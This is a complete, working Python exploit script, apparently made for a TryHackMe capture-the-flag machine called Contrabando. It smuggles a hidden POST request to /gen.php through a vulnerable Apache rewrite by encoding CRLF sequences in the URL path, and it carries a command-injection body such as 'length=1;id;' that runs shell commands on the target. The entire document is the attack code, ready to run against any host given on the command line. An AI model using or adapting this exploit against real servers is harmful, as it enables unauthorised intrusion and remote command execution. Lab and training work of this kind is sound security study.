#!/usr/bin/env python3
"""Send one POST through Contrabando's vulnerable Apache rewrite."""

import argparse
import socket
from urllib.parse import quote


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host", help="IP of the current TryHackMe Lab Machine")
    parser.add_argument("body", help="Decoded form body, e.g. length=1;id;")
    parser.add_argument("--port", type=int, default=80)
    args = parser.parse_args()

    body = args.body.encode("utf-8")
    injected = (
        "probe HTTP/1.1\r\n"
        "Host: localhost\r\n\r\n"
        "POST /gen.php HTTP/1.1\r\n"
        "Host: localhost\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n\r\n"
    ).encode("ascii") + body + b"\r\n\r\nGET /probe"
    path = "/page/" + quote(injected.decode("utf-8"), safe="/")
    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {args.host}\r\n"
        "Connection: close\r\n\r\n"
    ).encode("ascii")

    with socket.create_connection((args.host, args.port), timeout=10) as conn:
        conn.settimeout(10)
        conn.sendall(request)
        while True:
            try:
                chunk = conn.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            print(chunk.decode("utf-8", errors="replace"), end="")


if __name__ == "__main__":
    main()
